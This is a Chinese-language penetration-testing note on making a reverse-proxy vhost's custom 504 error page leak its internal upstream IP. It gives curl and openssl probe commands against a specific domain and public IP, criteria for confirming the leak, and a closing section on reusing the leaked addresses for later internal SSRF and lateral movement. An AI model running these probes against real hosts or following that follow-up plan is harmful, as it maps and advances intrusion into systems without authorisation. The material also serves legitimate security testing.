# 反代 vhost 504 超时错误页泄露内网源站 IP

## 适用面 / 原理
目标反代面板（nginx 系或自研）按 `server_name` 挂多个 vhost，其中某个 vhost 配的是
`proxy_pass http://<内网IP>:<port>`。当该内网 upstream 不可达（丢包/未监听/ACL 拦）时，
面板自研的错误页模板会把 upstream 地址、客户端出口 IP、Request ID 一起渲染进响应体：

```
<h1>504 Gateway Timeout</h1>
<p>The site is unavailable now, cause: Read origin site timeout.</p>
<address>Connection: 213.165.37.239 (Client) -&gt; 10.16.17.5 (Server)</address>
<address>Request ID: 1795131328062131000001.</address>
```

价值：确认该 vhost 是 `proxy_pass` 反代而不是本地面板；泄露内网网段与目标端口坐标（拓扑测绘）；
`cause: Read origin site timeout` 还说明反代侧能出网/能到该内网（TCP 未被 immediate refuse）。
零凭据、只读 GET，不改任何状态，严重度低但拓扑价值高。

## 前置条件
1. 能直连反代所在 IP:443（若域名走 CDN/防封调度，先拿源站 IP，用 `--resolve` 钉死，别被 CDN 的 5xx 页骗了）。
2. SNI 与 Host 都要填被测 vhost 域名——路由在 `server_name` 层，Host 不对就落到默认站，永远看不到该块的行为。
3. 客户端超时必须大于反代侧 `proxy_read_timeout`（nginx 常见 60s，本例实测约 45s 才吐 504）。用 `-m 100`。
4. 本机/执行机有系统代理、TUN、fake-ip 时必须 `--noproxy '*'`，否则超时与错误页都发生在中间层，得到假阴性。

## 复现步骤
```bash
VHOST=apijk.ch56789.com
IP=20.2.217.223

# 1) 基线：该 vhost 正常是否可达（有的 vhost 本来就 200，只是某些路径/后端起不来）
curl -sk -m 20 --noproxy '*' --resolve $VHOST:443:$IP https://$VHOST/ \
     -o /dev/null -w 'baseline %{http_code} %{size_download} %{time_total}\n'

# 2) 诱导：长时间等待，抓状态码/体积/耗时 + 原始响应落盘
curl -sk -m 100 --noproxy '*' --resolve $VHOST:443:$IP https://$VHOST/ \
     -D hdr.txt -o body.bin -w 'probe %{http_code} %{size_download} %{time_total}\n'

# 3) 关键对照：同一 TLS 连接，仅把 Host 换成同机另一个已知正常的 vhost
#    200 立刻回来 => 挂死属于 $VHOST 的 proxy_pass server 块，而非 TLS/SNI/网络问题
curl -sk -m 20 --noproxy '*' --resolve $VHOST:443:$IP \
     -H "Host: <another-working-vhost>" https://<another-working-vhost>/ \
     -o /dev/null -w 'control %{http_code} %{size_download} %{time_total}\n'

# 4) 提取泄露的内网坐标
strings body.bin | grep -Ei 'Connection:|Server\)|Request ID|origin'
```

纯 TLS 层也可以用 openssl 手工确认 SNI 分发是否正常：
```bash
openssl s_client -connect 20.2.217.223:443 -servername apijk.ch56789.com -quiet
```

## 判据（三条同时成立才算）
| 观测 | 含义 |
|---|---|
| HTTP/2 (或 1.1) 502/504，耗时 ≈ 反代 read_timeout（本例 45.6s，非 2~8s 立刻回） | 是 proxy_pass 读源站超时，不是反代自己崩 |
| 正文含 `Connection: <公网IP> (Client) -> <私网IP> (Server)` | 自研错误页直接泄露 upstream 内网地址（内网拓扑） |
| 同 TLS 连接换 Host 立刻 200 | vhost 级隔离成立，排除 TLS/SNI/整机挂死 |

附带信号：`cause: Read origin site timeout`（能连上但读不回，非 connect refused）说明反代到该内网的
路由存在，可用作后续内网 SSRF/横向的坐标；Request ID 格式可用于判断面板厂商/版本。

## 常见失败原因 / 误判
- **8 秒就断**：客户端或中间设备超时太短，根本没到反代 read_timeout；
- **只试一个路径就下结论**：`/api/jkkey` 等接口本就要 POST 且后端慢，应固定只读 `GET /` 做对照；
- **Host 对了但 SNI 没对**（或反过来）：部分面板 SNI 与 Host 双重匹配，两个必须一致；
- **走了 CDN**：拿到的是 CDN 的 504/522 页，正文是 cloudflare 模板——必须 `--resolve` 到源站 IP 并 `--noproxy '*'`；
- **上游立即可达但桩页返回 200 空体**：说明 upstream 活着，本条不成立，改看该 vhost 的正常攻击面；
- **面板用的是默认 nginx 错误页**：默认页不含 upstream IP，本条不成立（无泄露）。

## 后续用法
把拿到的 `10.x.x.x:port` 记入拓扑；若后续在内网拿到执行点（Pod、SSRF 的 TCP 打点、跳板），
可直接按该坐标探内网源站是否为本例同一套业务（同 vhost 的 Host 头 + 源站 IP 回打）。